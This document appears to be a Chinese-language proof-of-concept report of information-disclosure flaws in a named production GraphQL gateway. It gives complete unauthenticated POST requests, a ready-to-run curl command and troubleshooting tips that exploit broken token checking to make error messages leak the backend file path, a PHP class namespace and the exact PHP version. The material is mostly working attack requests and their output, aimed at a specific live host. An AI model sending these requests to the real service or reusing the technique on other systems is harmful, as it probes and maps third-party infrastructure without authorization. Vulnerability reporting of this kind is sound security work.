# DCD GraphQL 网关错误信息泄露（后端物理路径 + PHP 命名空间 + 精确版本）

## 前置条件
- 无需任何账号/密钥/有效 token（签名校验失效，token 传任意值即可）
- Content-Type: application/x-www-form-urlencoded
- 每个请求换新 Nonce（UUID），否则返回 Code 13（Nonce 防重放）
- 公共参数固定：BridgePlatformName=aqrcloud_web&appid=142&apiversion=1.0&platform=web
- 目标入口：https://dcdgateway.keledge.com/transfer/dcd/php/graphql

## ① 泄露后端物理根路径（createUpgrade.packageUrl → md5_file 报错）
POST /transfer/dcd/php/graphql
Content-Type: application/x-www-form-urlencoded

operationName=createUpgrade&query=mutation{createUpgrade(packageUrl:"http://127.0.0.1/a.apk",versionNumber:1){Id}}&variables={}&BridgePlatformName=aqrcloud_web&appid=142&apiversion=1.0&platform=web&Nonce=<uuid>&timestamp=2026-11-11 18:00:00&token=garbage_token_0000

响应（判据）：HTTP 200
{"Success":false,"Code":0,"Description":"md5_file(/kingchannels/project/dcd/dotnet/dotnet_transfer/wwwroot/a.apk): Failed to open stream: No such file or directory","Data":null}

原理：packageUrl 被拼进本地绝对路径做 md5_file()，PHP 报错把后端物理根路径 /kingchannels/project/dcd/dotnet/dotnet_transfer/wwwroot/ 原样回显 → 证明网关为 PHP 前端代理 .NET 后端（dotnet_transfer）。

## ② 泄露 PHP 命名空间（createUserInfo → Class not found）
POST /transfer/dcd/php/graphql
Content-Type: application/x-www-form-urlencoded

operationName=createUserInfo&query=mutation{createUserInfo(nickName:"x",password:"p",rePassword:"p",mobileNumber:"13800000000"){Id}}&variables={}&BridgePlatformName=aqrcloud_web&appid=142&apiversion=1.0&platform=web&Nonce=<uuid>&timestamp=2026-11-11 18:00:00&token=garbage_token_0000

响应（判据）：HTTP 200
{"Success":false,"Code":0,"Description":"Class \"app\\core\\Base\\GraphQLMutation\" not found","Data":null}

## ③ 泄露 PHP 精确版本（响应头）
任意 GraphQL 请求观察响应头：
X-Powered-By: PHP/8.2.35
Server: nginx

## curl 示例
curl -sk -X POST 'https://dcdgateway.keledge.com/transfer/dcd/php/graphql' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'operationName=createUpgrade' \
  --data-urlencode 'query=mutation{createUpgrade(packageUrl:"http://127.0.0.1/a.apk",versionNumber:1){Id}}' \
  --data-urlencode 'variables={}' \
  --data-urlencode 'BridgePlatformName=aqrcloud_web' \
  --data-urlencode 'appid=142' \
  --data-urlencode 'apiversion=1.0' \
  --data-urlencode 'platform=web' \
  --data-urlencode "Nonce=$(cat /proc/sys/kernel/random/uuid)" \
  --data-urlencode 'timestamp=2026-11-11 18:00:00' \
  --data-urlencode 'token=garbage_token_0000'

## 失败常见原因
- 复用旧 Nonce → 返回 Code 13（Nonce 防重放），每个请求必须换新 UUID
- 缺公共参数（BridgePlatformName/appid/apiversion/platform）或 token 缺失 → 签名/参数校验失败
- Content-Type 不是 application/x-www-form-urlencoded → 参数解析失败